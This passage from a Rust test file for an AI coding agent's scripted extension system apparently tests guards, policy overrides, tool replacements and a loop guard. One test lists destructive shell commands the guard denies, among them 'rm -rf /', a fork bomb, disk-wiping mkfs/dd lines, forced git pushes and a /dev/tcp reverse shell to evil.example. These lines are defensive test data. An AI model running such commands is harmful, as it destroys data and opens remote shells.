        // abab: X, Y, X, Y — the third dispatch proceeds, the fourth
        // blocks.
        let (runner, hub) = setup("runaway-guard");
        for (id, pattern) in [("a1", "x"), ("a2", "y"), ("a3", "x"), ("a4", "y")] {
            hub.fold_message(&msg("assistant", vec![tool_use(id, pattern)]));
        }
        let out = rt.block_on(runner.emit(call("a3", "x"))).outcome;
        assert!(!is_block(&out), "three alternations proceed: {out:?}");
        let out = rt.block_on(runner.emit(call("a4", "y"))).outcome;
        assert!(is_block(&out), "the A-B-A-B fourth call blocks: {out:?}");

        // polling: six consecutive same-name calls with changing
        // arguments — five proceed, six blocks.
        let (runner, hub) = setup("runaway-guard");
        for i in 1..=6 {
            hub.fold_message(&msg(
                "assistant",
                vec![tool_use(&format!("p{i}"), &format!("v{i}"))],
            ));
        }
        let out = rt.block_on(runner.emit(call("p5", "v5"))).outcome;
        assert!(!is_block(&out), "five changing calls proceed: {out:?}");
        let out = rt.block_on(runner.emit(call("p6", "v6"))).outcome;
        assert!(is_block(&out), "the sixth polling call blocks: {out:?}");

        // The exemption: the same six-call burst on a read-only exploration
        // tool (canonical registered name) proceeds — a search streak is
        // exploration, not polling, and blocking it would kill legitimate
        // work (the false positive minimax keeps remind-strength for).
        let tool_use_explore = |id: &str, pattern: &str| ContentBlock::ToolUse {
            id: id.to_string(),
            name: "grep_files".to_string(),
            input: serde_json::json!({ "pattern": pattern }),
            caller: None,
        };
        let call_explore = |id: &str, pattern: &str| {
            ExtensionEvent::ToolCall(codesmith_agent::extension::ToolCallEvent {
                id: id.to_string(),
                name: "grep_files".to_string(),
                input: serde_json::json!({ "pattern": pattern }),
            })
        };
        let (runner, hub) = setup("runaway-guard");
        for i in 1..=6 {
            hub.fold_message(&msg(
                "assistant",
                vec![tool_use_explore(&format!("x{i}"), &format!("q{i}"))],
            ));
        }
        let out = rt.block_on(runner.emit(call_explore("x6", "q6"))).outcome;
        assert!(
            !is_block(&out),
            "a grep_files burst is exploration, not polling: {out:?}"
        );
    }

    #[test]
    fn message_projection_duplicate_key_fails_load() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "dup-proj",
                r#"
                    register_message_projection("k", 0, |s, m| s);
                    register_message_projection("k", 0, |s, m| s);
                "#,
            ),
            kv_for(&dir, "dup-proj"),
            hub(),
        );
        assert!(matches!(m, Err(ExtensionError::Load(_))), "got {m:?}");
    }

    #[test]
    fn load_captures_registered_guard() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "guard-mod",
                r#"
                    register_guard(|e| {
                        if e.name == "exec_shell" && e.input.command.contains("rm -rf") {
                            "destructive command"
                        }
                    });
                "#,
            ),
            kv_for(&dir, "guard-mod"),
            hub(),
        )
        .expect("load");
        assert!(matches!(
            m.registrations().first(),
            Some(ScriptRegistration::Guard { .. })
        ));
    }

    #[test]
    fn guard_with_ctx_arity_fails_load() {
        // A `|e, ctx|` guard can never bind (guards receive one argument);
        // it must fail the configure replay, not abstain silently forever.
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "two-param-guard",
                r#"register_guard(|e, ctx| { if e.name == "exec_shell" { "no" } });"#,
            ),
            kv_for(&dir, "two-param-guard"),
            hub(),
        )
        .expect("compile + capture");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        let msg = rt
            .block_on(runner.load(&m))
            .expect_err("configure must fail")
            .to_string();
        assert!(msg.contains("single-parameter"), "{msg}");
    }

    #[test]
    fn guard_with_unresolvable_name_fails_load() {
        // A string FnPtr name cannot be coerced at the native call site, so
        // a typo'd guard already fails loud at capture — the deny control
        // never loads. (The configure-time metadata check additionally
        // rejects any FnPtr whose name is absent from the AST.)
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(&dir, "typo-guard", r#"register_guard("no_such_guard_fn");"#),
            kv_for(&dir, "typo-guard"),
            hub(),
        );
        let msg = m.expect_err("load must fail").to_string();
        assert!(msg.contains("Function not found"), "{msg}");
    }

    /// Route B end-to-end: script guard → runner load → `bind_core` →
    /// `ToolCall` emit. A matching call is denied with the mod-attributed
    /// reason; a non-matching call passes; a listener's `proceed()` cannot
    /// flip a guard's denial (monotonic ratchet); a broken guard abstains
    /// (fail-open, same policy as handler errors).
    #[test]
    fn guard_denies_matching_call_through_bound_runner() {
        use codesmith_agent::extension::HandlerOutcome;

        let runner = crate::ExtensionRunner::new();
        let dir = TempDir::new().unwrap();
        let rhai_mod = RhaiMod::load(
            &discovered_for(
                &dir,
                "safety",
                r#"
                    on("tool-call", |e| { proceed(); });
                    register_guard(|e| {
                        if e.name == "exec_shell" && e.input.command.contains("rm -rf") {
                            "destructive command"
                        }
                    });
                "#,
            ),
            kv_for(&dir, "safety"),
            hub(),
        )
        .expect("load mod");
        let rt = tokio::runtime::Runtime::new().expect("rt");
        rt.block_on(runner.load(&rhai_mod)).expect("configure");
        struct Ctx;
        #[async_trait]
        impl codesmith_agent::extension::ExtensionContext for Ctx {
            fn cwd(&self) -> &std::path::Path {
                std::path::Path::new(".")
            }
            fn mode(&self) -> codesmith_agent::extension::ExtensionMode {
                codesmith_agent::extension::ExtensionMode::Interactive
            }
            fn is_idle(&self) -> bool {
                true
            }
            fn signal(&self) -> tokio_util::sync::CancellationToken {
                tokio_util::sync::CancellationToken::new()
            }
            fn generation(&self) -> u64 {
                1
            }
        }
        impl codesmith_agent::extension::ExtensionCommandContext for Ctx {}
        runner.bind_core(Arc::new(Ctx));

        let call = |id: &str, command: &str| {
            ExtensionEvent::ToolCall(ToolCallEvent {
                id: id.to_string(),
                name: "exec_shell".to_string(),
                input: serde_json::json!({ "command": command }),
            })
        };

        // Matching call: the tool-call listener's `proceed()` runs first,
        // the guard then denies — and the denial is final.
        let denied = rt.block_on(runner.emit(call("t1", "rm -rf /tmp/x")));
        assert!(matches!(
            denied.outcome,
            HandlerOutcome::Block { ref reason }
                if reason == "guard (mod: safety): destructive command"
        ));

        // Non-matching call (an if without an else yields `()` = abstain).
        let allowed = rt.block_on(runner.emit(call("t2", "ls -la")));
        assert!(matches!(allowed.outcome, HandlerOutcome::Continue));
    }

    #[test]
    fn guard_script_error_abstains_fail_open() {
        let runner = crate::ExtensionRunner::new();
        let dir = TempDir::new().unwrap();
        let rhai_mod = RhaiMod::load(
            &discovered_for(
                &dir,
                "broken-guard",
                r#"register_guard(|e| { let z = 1 / 0; "never" });"#,
            ),
            kv_for(&dir, "broken-guard"),
            hub(),
        )
        .expect("load mod");
        let rt = tokio::runtime::Runtime::new().expect("rt");
        rt.block_on(runner.load(&rhai_mod)).expect("configure");
        struct Ctx;
        #[async_trait]
        impl codesmith_agent::extension::ExtensionContext for Ctx {
            fn cwd(&self) -> &std::path::Path {
                std::path::Path::new(".")
            }
            fn mode(&self) -> codesmith_agent::extension::ExtensionMode {
                codesmith_agent::extension::ExtensionMode::Interactive
            }
            fn is_idle(&self) -> bool {
                true
            }
            fn signal(&self) -> tokio_util::sync::CancellationToken {
                tokio_util::sync::CancellationToken::new()
            }
            fn generation(&self) -> u64 {
                1
            }
        }
        impl codesmith_agent::extension::ExtensionCommandContext for Ctx {}
        runner.bind_core(Arc::new(Ctx));

        let out = rt.block_on(runner.emit(ExtensionEvent::ToolCall(ToolCallEvent {
            id: "t1".to_string(),
            name: "exec_shell".to_string(),
            input: serde_json::json!({ "command": "anything" }),
        })));
        assert!(matches!(
            out.outcome,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
    }

    struct PolicyCtx;
    #[async_trait::async_trait]
    impl codesmith_agent::extension::ExtensionContext for PolicyCtx {
        fn cwd(&self) -> &std::path::Path {
            std::path::Path::new(".")
        }
        fn mode(&self) -> codesmith_agent::extension::ExtensionMode {
            codesmith_agent::extension::ExtensionMode::Interactive
        }
        fn is_idle(&self) -> bool {
            true
        }
        fn signal(&self) -> tokio_util::sync::CancellationToken {
            tokio_util::sync::CancellationToken::new()
        }
        fn generation(&self) -> u64 {
            1
        }
    }
    impl codesmith_agent::extension::ExtensionCommandContext for PolicyCtx {}

    #[test]
    fn register_policy_captures_validates_and_flushes() {
        let dir = TempDir::new().unwrap();
        // Unknown kind fails the load (fail loud).
        let bad = RhaiMod::load(
            &discovered_for(
                &dir,
                "bad-policy",
                r#"register_policy("no-such-kind", #{ x: 1 });"#,
            ),
            kv_for(&dir, "bad-policy"),
            hub(),
        );
        assert!(bad.is_err(), "{bad:?}");

        // Valid registration: captured at load, replayed at configure,
        // flushed last-wins, published to the bound store.
        let first = RhaiMod::load(
            &discovered_for(
                &dir,
                "pol-a",
                r#"register_policy("output-diff", #{ context_radius: 1 });"#,
            ),
            kv_for(&dir, "pol-a"),
            hub(),
        )
        .unwrap();
        let second = RhaiMod::load(
            &discovered_for(
                &dir,
                "pol-b",
                r#"register_policy("output-diff", #{ context_radius: 7 });"#,
            ),
            kv_for(&dir, "pol-b"),
            hub(),
        )
        .unwrap();

        let runner = crate::ExtensionRunner::new();
        // A store of this test's own. The un-bound default is the
        // process-wide one, which every other runner in this binary
        // republishes on its own flush — unlocked.
        let store = codesmith_agent::policy::PolicyStore::new();
        runner.bind_policy_store(store.clone());
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&first)).unwrap();
        rt.block_on(runner.load(&second)).unwrap();
        runner.bind_core(std::sync::Arc::new(PolicyCtx));

        // Last-wins: pol-b loaded after pol-a.
        assert_eq!(
            runner.bound_policy(codesmith_agent::policy::PolicyKind::OutputDiff),
            Some(serde_json::json!({"context_radius": 7}))
        );
        assert_eq!(
            store.get(codesmith_agent::policy::PolicyKind::OutputDiff),
            Some(serde_json::json!({"context_radius": 7}))
        );
        runner.clear_policies();
        assert!(
            store
                .get(codesmith_agent::policy::PolicyKind::OutputDiff)
                .is_none()
        );
    }

    /// Unloading a mod that registered policy overrides leaves no residue:
    /// published set falls back per kind (builtin default for a
    /// kind only the unloaded mod touched; a survivor's override still
    /// effective for shared kinds), and the resolved-policy view's source
    /// falls back to the builtin id.
    #[test]
    fn unload_policy_mod_falls_back_and_survivor_overrides_stay() {
        let dir = TempDir::new().unwrap();
        // pol-a overrides output-diff + compact-policy; pol-b overrides
        // output-diff (last-wins over pol-a) + shell-output.
        let a = RhaiMod::load(
            &discovered_for(
                &dir,
                "pol-a",
                r#"register_policy("output-diff", #{ context_radius: 5 });
                   register_policy("compact-policy", #{ cache_trigger_threshold: 1024 });"#,
            ),
            kv_for(&dir, "pol-a"),
            hub(),
        )
        .unwrap();
        let b = RhaiMod::load(
            &discovered_for(
                &dir,
                "pol-b",
                r#"register_policy("output-diff", #{ context_radius: 7 });
                   register_policy("shell-output", #{ max_output_size: 9000 });"#,
            ),
            kv_for(&dir, "pol-b"),
            hub(),
        )
        .unwrap();

        let runner = crate::ExtensionRunner::new();
        // This test's own store — see the test above.
        let store = codesmith_agent::policy::PolicyStore::new();
        runner.bind_policy_store(store.clone());
        let rt = tokio::runtime::Runtime::new().unwrap();
        runner.bind_core(std::sync::Arc::new(PolicyCtx));
        // Builtin tier first — the baseline the fallbacks must land on.
        for (_, m) in crate::script::builtin::load_builtin_mods(hub(), &[]) {
            let m = m.expect("builtin mod compiles");
            rt.block_on(runner.bind_mod(std::sync::Arc::new(m)))
                .expect("bind builtin");
        }
        rt.block_on(runner.bind_mod(std::sync::Arc::new(a)))
            .expect("bind pol-a");
        rt.block_on(runner.bind_mod(std::sync::Arc::new(b)))
            .expect("bind pol-b");

        // Pre-unload winners (ALL order): output-diff → pol-b (last-wins
        // over pol-a), shell-output → pol-b, compact-policy → pol-a,
        // untouched kind → its builtin.
        let sources: Vec<(&'static str, String)> = runner
            .resolved_policies()
            .iter()
            .map(|entry| (entry.kind.kebab_name(), entry.source.clone()))
            .collect();
        assert_eq!(
            sources,
            vec![
                ("output-diff", "pol-b".to_string()),
                ("shell-output", "pol-b".to_string()),
                ("compact-policy", "pol-a".to_string()),
                (
                    "large-output-route",
                    "builtin-large-output-route".to_string()
                ),
                ("working-set", "builtin-working-set".to_string()),
                (
                    "knowledge-on-demand",
                    "builtin-knowledge-on-demand".to_string()
                ),
                ("lats-policy", "builtin-lats-policy".to_string()),
                ("goal-loop-policy", "builtin-goal-loop-policy".to_string()),
                ("tool-output-gate", "builtin-tool-output-gate".to_string()),
            ]
        );
        assert_eq!(
            store.get(codesmith_agent::policy::PolicyKind::OutputDiff),
            Some(serde_json::json!({"context_radius": 7}))
        );

        // Unload pol-a: snapshot falls back per kind, survivors stay.
        let outcome = rt.block_on(runner.unload_retained_mod("pol-a"));
        assert!(outcome.evicted, "{outcome:?}");
        assert_eq!(outcome.replayed, 10, "{outcome:?}"); // 9 builtins + pol-b
        assert!(outcome.errors.is_empty(), "{outcome:?}");
        // Survivor's override still effective (not fallen back to builtin).
        assert_eq!(
            store.get(codesmith_agent::policy::PolicyKind::OutputDiff),
            Some(serde_json::json!({"context_radius": 7}))
        );
        assert_eq!(
            store.get(codesmith_agent::policy::PolicyKind::ShellOutput),
            Some(serde_json::json!({"max_output_size": 9000}))
        );
        // pol-a-only kind falls back to the builtin default (drift guard:
        // compare against the embedded tier, not a hardcoded copy).
        let builtin_compact = crate::script::builtin::builtin_policy_defaults()
            .into_iter()
            .find(|(kind, _)| *kind == codesmith_agent::policy::PolicyKind::CompactPolicy)
            .map(|(_, config)| config);
        assert_eq!(
            store.get(codesmith_agent::policy::PolicyKind::CompactPolicy),
            builtin_compact
        );
        // The view's source falls back to the builtin id too.
        let compact_source = runner
            .resolved_policies()
            .into_iter()
            .find(|entry| entry.kind == codesmith_agent::policy::PolicyKind::CompactPolicy)
            .map(|entry| entry.source);
        assert_eq!(compact_source, Some("builtin-compact-policy".to_string()));

        runner.clear_policies();
    }

    #[test]
    fn builtin_mods_compile_and_register_defaults() {
        for (id, m) in crate::script::builtin::load_builtin_mods(hub(), &[]) {
            let m = m.unwrap_or_else(|e| panic!("builtin {id} must compile: {e}"));
            assert!(
                !m.registrations().is_empty(),
                "builtin {id} registers nothing"
            );
            for reg in m.registrations() {
                assert!(
                    matches!(reg, ScriptRegistration::Policy { .. }),
                    "builtin {id} carries only policy registrations"
                );
            }
        }
        // The compiled-default view agrees with the builtin registration
        // (drift guard shared with agent-runtime's output_policy tests).
        let defaults = crate::script::builtin::builtin_policy_defaults();
        let shell = defaults
            .iter()
            .find(|(k, _)| *k == codesmith_agent::policy::PolicyKind::ShellOutput)
            .map(|(_, v)| v.clone())
            .expect("builtin shell-output policy present");
        assert_eq!(shell["max_output_size"], serde_json::json!(30_000));
        assert_eq!(shell["head_bytes"], serde_json::json!(22_000));
        assert_eq!(shell["tail_bytes"], serde_json::json!(8_000));
        let compact = defaults
            .iter()
            .find(|(k, _)| *k == codesmith_agent::policy::PolicyKind::CompactPolicy)
            .map(|(_, v)| v.clone())
            .expect("builtin compact-policy present");
        assert_eq!(
            compact["cache_trigger_threshold"],
            serde_json::json!(32 * 1024)
        );
        assert_eq!(compact["time_trigger_gap_secs"], serde_json::json!(3600));
        assert_eq!(
            compact["cleared_placeholder"],
            serde_json::json!("[tool result cleared for context economy]")
        );
        let route = defaults
            .iter()
            .find(|(k, _)| *k == codesmith_agent::policy::PolicyKind::LargeOutputRoute)
            .map(|(_, v)| v.clone())
            .expect("builtin large-output-route policy present");
        assert_eq!(route["threshold_tokens"], serde_json::json!(4_096));
        assert_eq!(route["per_tool"], serde_json::json!({}));
        let kod = defaults
            .iter()
            .find(|(k, _)| *k == codesmith_agent::policy::PolicyKind::KnowledgeOnDemand)
            .map(|(_, v)| v.clone())
            .expect("builtin knowledge-on-demand policy present");
        assert_eq!(kod["max_session_bytes"], serde_json::json!(500_000));
        assert_eq!(kod["max_entrypoint_lines"], serde_json::json!(200));
        assert_eq!(kod["max_entrypoint_bytes"], serde_json::json!(25_000));
        assert_eq!(
            kod["enabled_types"],
            serde_json::json!(["user", "feedback", "project", "reference"])
        );
        let lats = defaults
            .iter()
            .find(|(k, _)| *k == codesmith_agent::policy::PolicyKind::LatsPolicy)
            .map(|(_, v)| v.clone())
            .expect("builtin lats-policy present");
        assert_eq!(lats["width"], serde_json::json!(3));
        assert_eq!(lats["depth"], serde_json::json!(2));
        assert_eq!(lats["beam"], serde_json::json!(2));
    }

    #[test]
    fn example_replace_tool_loads_and_delegates() {
        let dir = TempDir::new().unwrap();
        let source = include_str!("../../../../examples/mods/replace-tool/mod.rhai");
        let m = RhaiMod::load_source(
            "replace-tool",
            "Replace a built-in tool",
            "0.1.0",
            source.to_string(),
            kv_for(&dir, "replace-tool"),
            hub(),
        )
        .expect("load replace-tool example");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));

        // The replacement bound for `list_dir`…
        let repl = runner
            .bound_replacements()
            .into_iter()
            .find(|(n, _)| n == "list_dir")
            .expect("list_dir replacement bound");
        // …and it delegates the (round-tripped) input to the incumbent.
        let ctx: Arc<dyn codesmith_agent::extension::ExtensionContext> = Arc::new(PerModCtx);
        let out = rt
            .block_on(repl.1.execute(serde_json::json!({"path": "src"}), &*ctx))
            .expect("replacement executes");
        match out {
            codesmith_agent::extension::ReplacementOutcome::Delegate(Some(v)) => {
                assert_eq!(v, serde_json::json!({"path": "src"}));
            }
            other => panic!("expected Delegate(Some), got {other:?}"),
        }
        // The side effect rode along (KV count incremented by the callback).
        assert_eq!(
            kv_for(&dir, "replace-tool").get("calls"),
            Some(serde_json::json!(1))
        );
    }

    // === opt-in tool hardening (Compare CodingTools ports) ====================

    fn opt_in_mod(id: &str) -> RhaiMod {
        let source = match id {
            "grep-guard" => include_str!("builtin/grep_guard.rhai"),
            "edit-input-guard" => include_str!("builtin/edit_input_guard.rhai"),
            "reject-templates" => include_str!("builtin/reject_templates.rhai"),
            _ => panic!("unknown opt-in mod {id}"),
        };
        RhaiMod::load_source(
            id,
            id,
            "0.1.0",
            source.to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("opt-in tool mod compiles")
    }

    /// grep-guard: an empty pattern is refused with a corrective action;
    /// comma-separated include globs split (brace groups pass through).
    #[test]
    fn grep_guard_normalizes_input_and_refuses_empty_patterns() {
        let m = opt_in_mod("grep-guard");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));
        // The canonical registered name — the mod once targeted `grep` and
        // silently no-opped against the real registry.
        let repl = runner
            .bound_replacements()
            .into_iter()
            .find(|(n, _)| n == "grep_files")
            .expect("grep_files replacement bound");
        let ctx: Arc<dyn codesmith_agent::extension::ExtensionContext> = Arc::new(PerModCtx);

        // Empty pattern → err with the corrective template.
        let out = rt
            .block_on(repl.1.execute(serde_json::json!({"pattern": "  "}), &*ctx))
            .expect("executes");
        match out {
            codesmith_agent::extension::ReplacementOutcome::Complete(res) => {
                assert!(!res.success, "empty pattern refused");
                assert!(
                    res.content.contains("NEVER retry"),
                    "denial carries the discipline: {}",
                    res.content
                );
            }
            other => panic!("expected Complete(err), got {other:?}"),
        }

        // Comma glob splits; brace groups survive; other fields pass.
        let out = rt
            .block_on(repl.1.execute(
                serde_json::json!({
                    "pattern": "TODO",
                    "include": ["src/**/{ts,tsx}", "rs, md"],
                    "path": ".",
                }),
                &*ctx,
            ))
            .expect("executes");
        match out {
            codesmith_agent::extension::ReplacementOutcome::Delegate(Some(v)) => {
                assert_eq!(
                    v["include"],
                    serde_json::json!(["src/**/{ts,tsx}", "rs", "md"])
                );
                assert_eq!(v["pattern"], "TODO");
            }
            other => panic!("expected Delegate(Some), got {other:?}"),
        }

        // Off-schema `include` (a string, null) passes through unchanged:
        // the incumbent parses it defensively, so the guard must not raise.
        for include in [serde_json::json!("*.rs"), serde_json::json!(null)] {
            let out = rt
                .block_on(repl.1.execute(
                    serde_json::json!({"pattern": "TODO", "include": include.clone()}),
                    &*ctx,
                ))
                .unwrap_or_else(|err| panic!("include={include} must not raise: {err}"));
            match out {
                codesmith_agent::extension::ReplacementOutcome::Delegate(Some(v)) => {
                    assert_eq!(v["include"], include);
                }
                other => panic!("expected Delegate(Some) for include={include}, got {other:?}"),
            }
        }
    }

    /// edit-input-guard: identical search/replace and a disproportionate
    /// replacement are blocked with corrective templates; a normal edit
    /// proceeds.
    #[tokio::test]
    async fn edit_input_guard_blocks_wrong_edits_with_remedies() {
        let m = opt_in_mod("edit-input-guard");
        let runner = Arc::new(crate::ExtensionRunner::new());
        runner.load(&m).await.expect("configure edit-input-guard");
        runner.bind_core(Arc::new(PerModCtx));
        let out = runner
            .emit(ExtensionEvent::ToolCall(ToolCallEvent {
                id: "t1".into(),
                name: "edit_file".into(),
                input: serde_json::json!({
                    "path": "a.rs", "search": "let x = 1;", "replace": "let x = 1;"
                }),
            }))
            .await;
        match out.outcome {
            codesmith_agent::extension::HandlerOutcome::Block { reason, .. } => {
                assert!(reason.contains("edits nothing"), "{reason}");
                assert!(reason.contains("NEVER retry"), "{reason}");
            }
            other => panic!("identical search/replace blocked, got {other:?}"),
        }

        let out = runner
            .emit(ExtensionEvent::ToolCall(ToolCallEvent {
                id: "t2".into(),
                name: "edit_file".into(),
                input: serde_json::json!({
                    "path": "a.rs",
                    "search": "let x = 1;",
                    "replace": "let x = 1;\nlet y = 2;\nlet z = 3;\nlet w = 4;\nlet v = 5;\n"
                }),
            }))
            .await;
        match out.outcome {
            codesmith_agent::extension::HandlerOutcome::Block { reason, .. } => {
                assert!(reason.contains("disproportionately"), "{reason}");
            }
            other => panic!("disproportionate replacement blocked, got {other:?}"),
        }

        // A 1:1 replacement proceeds.
        let out = runner
            .emit(ExtensionEvent::ToolCall(ToolCallEvent {
                id: "t3".into(),
                name: "edit_file".into(),
                input: serde_json::json!({
                    "path": "a.rs", "search": "let x = 1;", "replace": "let x = 2;"
                }),
            }))
            .await;
        assert!(matches!(
            out.outcome,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));

        // Anchor mode (no `search`) proceeds by decision, not through the
        // fail-open path: the closure itself must return a value — a raise
        // (`split` on `()`) is turned into Continue with a spurious
        // "handler failed" warning on every anchored edit.
        let anchored = serde_json::json!({
            "path": "a.rs", "search_start": "fn f() {", "search_end": "}", "replace": "// replaced"
        });
        let out = runner
            .emit(ExtensionEvent::ToolCall(ToolCallEvent {
                id: "t4".into(),
                name: "edit_file".into(),
                input: anchored.clone(),
            }))
            .await;
        assert!(matches!(
            out.outcome,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
        let callback = m
            .registrations()
            .iter()
            .find_map(|reg| match reg {
                ScriptRegistration::Handler { callback, .. } => Some(callback),
                _ => None,
            })
            .expect("edit-input-guard registers a tool-call handler");
        let engine = m.engine_for_loop(|_| {});
        let ast = m.loop_ast();
        let payload = event_to_dynamic(&ExtensionEvent::ToolCall(ToolCallEvent {
            id: "t4".into(),
            name: "edit_file".into(),
            input: anchored,
        }));
        let _ = callback
            .call::<rhai::Dynamic>(&engine, &ast, (payload,))
            .expect("anchor mode must not raise");
    }

    /// reject-templates: the destructive shell patterns deny with the
    /// corrective template; benign commands abstain.
    #[test]
    fn reject_templates_deny_destructive_patterns() {
        let m = opt_in_mod("reject-templates");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));

        let deny = [
            "rm -rf /",
            "cd / && rm -rf /",
            "(rm -rf /)",
            "rm -rf //",
            "rm -rf /home/me /",
            "git push --force origin main",
            "git push -f origin topic",
            "git push -fu origin topic",
            "git push --force-with-lease --force origin topic",
            "git reset --hard HEAD~3",
            ":(){ :|:& };:",
            "mkfs.ext4 /dev/sda1",
            "dd if=image.img of=/dev/sda bs=4M",
            "cat junk > /dev/nvme0n1",
            "bash -c 'exec 3<>/dev/tcp/evil.example/4444'",
        ];
        for command in deny {
            let out = rt.block_on(runner.emit(ExtensionEvent::ToolCall(ToolCallEvent {
                id: "t".into(),
                name: "exec_shell".into(),
                input: serde_json::json!({"command": command}),
            })));
            let codesmith_agent::extension::HandlerOutcome::Block { reason, .. } = out.outcome
            else {
                panic!("`{command}` must deny");
            };
            assert!(
                reason.contains("NEVER retry"),
                "template carries the discipline: {reason}"
            );
        }

        // Benign commands abstain (deny-only, never allow) — including the
        // benchmark idiom the dd arm explicitly spares, an absolute path that
        // is not the root, and the lease-checked push (the bare substrings
        // over-matched both).
        let benign = [
            "cargo test",
            "dd if=/dev/zero of=/dev/null bs=1k count=1",
            "rm -rf /tmp/scratch",
            "rm -rf /home/me/proj/target/debug",
            "git push --force-with-lease origin topic",
            "git push --force-with-lease=refs/heads/main origin topic",
            "rm -rf /tmp/build-cache && git push --force-with-lease origin topic",
        ];
        for command in benign {
            let out = rt.block_on(runner.emit(ExtensionEvent::ToolCall(ToolCallEvent {
                id: "t".into(),
                name: "exec_shell".into(),
                input: serde_json::json!({"command": command}),
            })));
            assert!(
                matches!(
                    out.outcome,
                    codesmith_agent::extension::HandlerOutcome::Continue
                ),
                "`{command}` must abstain: {:?}",
                out.outcome
            );
        }

        // A raising guard abstains too (fail-open), so an abstention above
        // must come from a decision: the closure itself returns a value for
        // every command — a denial string, or unit.
        let callback = m
            .registrations()
            .iter()
            .find_map(|reg| match reg {
                ScriptRegistration::Guard { callback } => Some(callback),
                _ => None,
            })
            .expect("reject-templates registers a guard");
        let engine = m.engine_for_loop(|_| {});
        let ast = m.loop_ast();
        let sweep = deny
            .iter()
            .map(|c| (c, true))
            .chain(benign.iter().map(|c| (c, false)));
        for (command, denies) in sweep {
            let payload = event_to_dynamic(&ExtensionEvent::ToolCall(ToolCallEvent {
                id: "t".into(),
                name: "exec_shell".into(),
                input: serde_json::json!({"command": command}),
            }));
            let ret = callback
                .call::<rhai::Dynamic>(&engine, &ast, (payload,))
                .unwrap_or_else(|err| panic!("`{command}` must not raise: {err}"));
            assert_eq!(
                ret.clone().try_cast::<String>().is_some(),
                denies,
                "`{command}` -> {ret}"
            );
        }
    }

    /// reject-templates covers `task_shell_start` (the same shell under
    /// another name) and abstains cleanly when there is no command to
    /// inspect: `exec_shell_wait` carries a `task_id` only — reading its
    /// `command` as `()` raised on every poll (fail-open, with an
    /// error-level "mod guard never bound" log).
    #[test]
    fn reject_templates_covers_task_shell_start_and_abstains_without_a_command() {
        let m = opt_in_mod("reject-templates");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));

        let out = rt.block_on(runner.emit(ExtensionEvent::ToolCall(ToolCallEvent {
            id: "t".into(),
            name: "task_shell_start".into(),
            input: serde_json::json!({"command": "git reset --hard HEAD~3"}),
        })));
        assert!(
            matches!(
                out.outcome,
                codesmith_agent::extension::HandlerOutcome::Block { .. }
            ),
            "task_shell_start must deny `git reset --hard`: {:?}",
            out.outcome
        );

        // The guard closure itself: a call without a command returns a
        // value. A raise is fail-open too, but it logs an error on every
        // such call and points the user at the wrong cause.
        let callback = m
            .registrations()
            .iter()
            .find_map(|reg| match reg {
                ScriptRegistration::Guard { callback } => Some(callback),
                _ => None,
            })
            .expect("reject-templates registers a guard");
        let engine = m.engine_for_loop(|_| {});
        let ast = m.loop_ast();
        for (name, input) in [
            (
                "exec_shell_wait",
                serde_json::json!({"task_id": "t1", "timeout_ms": 1000}),
            ),
            ("exec_shell", serde_json::json!({})),
        ] {
            let payload = event_to_dynamic(&ExtensionEvent::ToolCall(ToolCallEvent {
                id: "t".into(),
                name: name.into(),
                input,
            }));
            let ret = callback
                .call::<rhai::Dynamic>(&engine, &ast, (payload,))
                .unwrap_or_else(|err| panic!("`{name}` without a command must not raise: {err}"));
            assert!(ret.is_unit(), "`{name}` without a command abstains: {ret}");
        }
    }

    // === coverage: reason payloads, transform seams, native error arms =======

    /// `SessionStart` / `ProjectTrust` payloads stamp their reason field
    /// (`session_reason` / `trust_reason`) — every enum variant round-trips
    /// as its kebab name.
    #[test]
    fn event_to_dynamic_session_and_trust_reasons() {
        use codesmith_agent::extension::{SessionReason, TrustReason};
        for (reason, name) in [
            (SessionReason::Startup, "startup"),
            (SessionReason::Reload, "reload"),
            (SessionReason::New, "new"),
            (SessionReason::Resume, "resume"),
            (SessionReason::Fork, "fork"),
        ] {
            let map = event_to_dynamic(&ExtensionEvent::SessionStart { reason })
                .try_cast::<rhai::Map>()
                .expect("payload map");
            assert_eq!(
                map.get("reason")
                    .and_then(|d| d.clone().try_cast::<String>()),
                Some(name.to_string()),
                "{name:?}"
            );
        }
        for (reason, name) in [
            (TrustReason::FirstLoad, "first-load"),
            (TrustReason::Trusted, "trusted"),
            (TrustReason::Untrusted, "untrusted"),
        ] {
            let map = event_to_dynamic(&ExtensionEvent::ProjectTrust { reason })
                .try_cast::<rhai::Map>()
                .expect("payload map");
            assert_eq!(
                map.get("reason")
                    .and_then(|d| d.clone().try_cast::<String>()),
                Some(name.to_string()),
                "{name:?}"
            );
        }
    }

    /// `before-provider-request`'s writable field: a role-bearing message
    /// array replaces the payload's messages; anything else warns and
    /// keeps the running event.
    #[test]
    fn merge_transform_before_provider_request_messages() {
        use codesmith_agent::extension::BeforeProviderRequestEvent;
        let event = ExtensionEvent::BeforeProviderRequest(BeforeProviderRequestEvent {
            messages: serde_json::json!([{"role": "user", "content": "old"}]),
        });

        // Valid: array of role-bearing maps.
        let mut fields = rhai::Map::new();
        fields.insert(
            "messages".into(),
            json_to_dynamic(&serde_json::json!([
                {"role": "user", "content": "rewritten"},
